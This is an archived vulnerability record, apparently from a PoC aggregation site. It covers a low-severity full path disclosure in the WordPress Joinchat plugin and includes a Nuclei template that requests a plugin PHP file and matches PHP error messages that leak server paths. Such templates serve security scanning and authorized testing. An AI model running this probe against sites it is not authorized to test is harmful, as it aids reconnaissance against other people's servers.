---
title: 'wordpress-joinchat-fpd: WordPress Joinchat - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Joinchat
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-joinchat-fpd.yaml
biupoc_url: https://poc.biu.life/ti/iOVcBB93dmoB7npWs2mIbM45r5AwJmhXJfZ9rZNKiKDxbqS6D7LJr4tB7Nv5NwDotM1gX_4_mtgHJAwYNBhS9CNvbu3XwduKkk5pnSMZMo8
references:
- https://pentest-tools-epknruevu-pentest-tools.vercel.app/vulnerabilities-exploits/wordpress-joinchat-full-path-disclosure_28747
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/602506d613c8420d873c3ef37d9d1a6192002600
---

# wordpress-joinchat-fpd: WordPress Joinchat - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iOVcBB93dmoB7npWs2mIbM45r5AwJmhXJfZ9rZNKiKDxbqS6D7LJr4tB7Nv5NwDotM1gX_4_mtgHJAwYNBhS9CNvbu3XwduKkk5pnSMZMo8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Joinchat
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

WordPress Plugin Joinchat files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-joinchat-fpd

info:
  name: WordPress Joinchat - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Joinchat files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/creame-whatsapp-me/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/creame-whatsapp-me"
  tags: wp,wordpress,wp-plugin,fpd,creame-whatsapp-me,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/creame-whatsapp-me/includes/class-joinchat-elementor-finder.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "creame-whatsapp-me")'
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4b0a00483046022100abebd5820f6d9c5f7043cbfce25e13178a9121ef298daf8640815d6cd6112485022100a5c344285c2aa7715bb45a20d249d70fdd4ffa526243c26a4e68d798aea16b75:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-joinchat-fpd-wordpress-joinchat-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-joinchat-fpd-wordpress-joinchat-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-joinchat-fpd.yaml
- https://pentest-tools-epknruevu-pentest-tools.vercel.app/vulnerabilities-exploits/wordpress-joinchat-full-path-disclosure_28747
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://cve.imfht.com/poc_detail/602506d613c8420d873c3ef37d9d1a6192002600
